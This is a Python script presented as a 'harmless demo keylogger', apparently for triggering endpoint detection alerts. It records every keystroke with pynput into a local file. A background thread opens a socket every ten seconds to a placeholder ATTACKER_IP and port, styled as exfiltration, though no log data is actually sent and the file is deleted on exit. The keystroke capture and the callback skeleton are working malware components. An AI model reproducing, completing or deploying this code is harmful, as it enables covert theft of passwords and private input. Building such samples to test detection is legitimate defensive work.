import time
import os
import socket
from pynput.keyboard import Listener, Key
import threading

# --- Configuration ---
LOG_FILE = "temp_keylog.txt"
ATTACKER_IP = "10.0.0.1" 
ATTACKER_PORT = 8080 
EXFILTRATION_INTERVAL = 10 # Check every 10 seconds

print(f"--- Harmless Demo Keylogger (Continuous) ---")
print(f"1. Listening for keystrokes (type in this window!)")
print(f"2. Writing to '{LOG_FILE}' (triggers 'Abnormal Write')")
print(f"3. Connecting to a fake attacker IP every {EXFILTRATION_INTERVAL} seconds (triggers 'Network')")
print(f"\n*** START TYPING NOW. Press 'Esc' to stop the script. ***")

# We use a global variable to control the continuous exfiltration loop
exfil_active = True

def on_press(key):
    """Callback for when a key is pressed."""
    global exfil_active
    try:
        with open(LOG_FILE, "a") as f:
            if key == Key.esc:
                print("\n[KEYLOGGER STOPPED] Escape pressed. Stopping all threads...")
                exfil_active = False # Signal the exfiltration loop to stop
                return False         # Stops the pynput listener
            
            # Write keypress, simulating logging
            f.write(f"{key} ")
            
    except Exception as e:
        print(f"Error writing to log: {e}")

def simulate_exfiltration():
    """Continuously runs in a separate thread to simulate sending data."""
    global exfil_active
    while exfil_active:
        try:
            if os.path.exists(LOG_FILE) and os.path.getsize(LOG_FILE) > 0:
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                    s.settimeout(2)
                    print(f"\n[EXFILTRATION] Attempting connection to {ATTACKER_IP}:{ATTACKER_PORT}...")
                    s.connect((ATTACKER_IP, ATTACKER_PORT))
                    print("[EXFILTRATION] Simulation: Data sent (This line should rarely appear).")
            
        except socket.timeout:
            print("[EXFILTRATION] Simulation: Connection timed out (Expected failure).")
        except socket.error as e:
            if exfil_active: # Only print error if script is still active
                 print(f"[EXFILTRATION] Simulation: Connection failed (Expected failure): {e}")
        except Exception as e:
            print(f"[EXFILTRATION] An unexpected error occurred: {e}")

        # Wait for the next check
        time.sleep(EXFILTRATION_INTERVAL)

# --- Main Execution ---
def main():
    # 1. Start the keyboard listener in a non-blocking way
    listener = Listener(on_press=on_press)
    listener.start()
    
    # 2. Start the exfiltration loop in a separate thread
    exfil_thread = threading.Thread(target=simulate_exfiltration, daemon=True)
    exfil_thread.start()

    try:
        # Block the main thread here. The script will now run forever until 
        # the listener is stopped (by pressing 'Esc') or Ctrl+C is pressed.
        listener.join() 
        exfil_thread.join() # Wait for exfil thread to stop

    except KeyboardInterrupt:
        print("\n[KEYLOGGER STOPPED] Ctrl+C pressed by user.")
    finally:
        # Cleanup routine
        if os.path.exists(LOG_FILE):
            os.remove(LOG_FILE)
            print(f"[CLEANUP] Successfully removed {LOG_FILE}.")
        print("Demo script fully exited.")

if __name__ == "__main__":
    main()
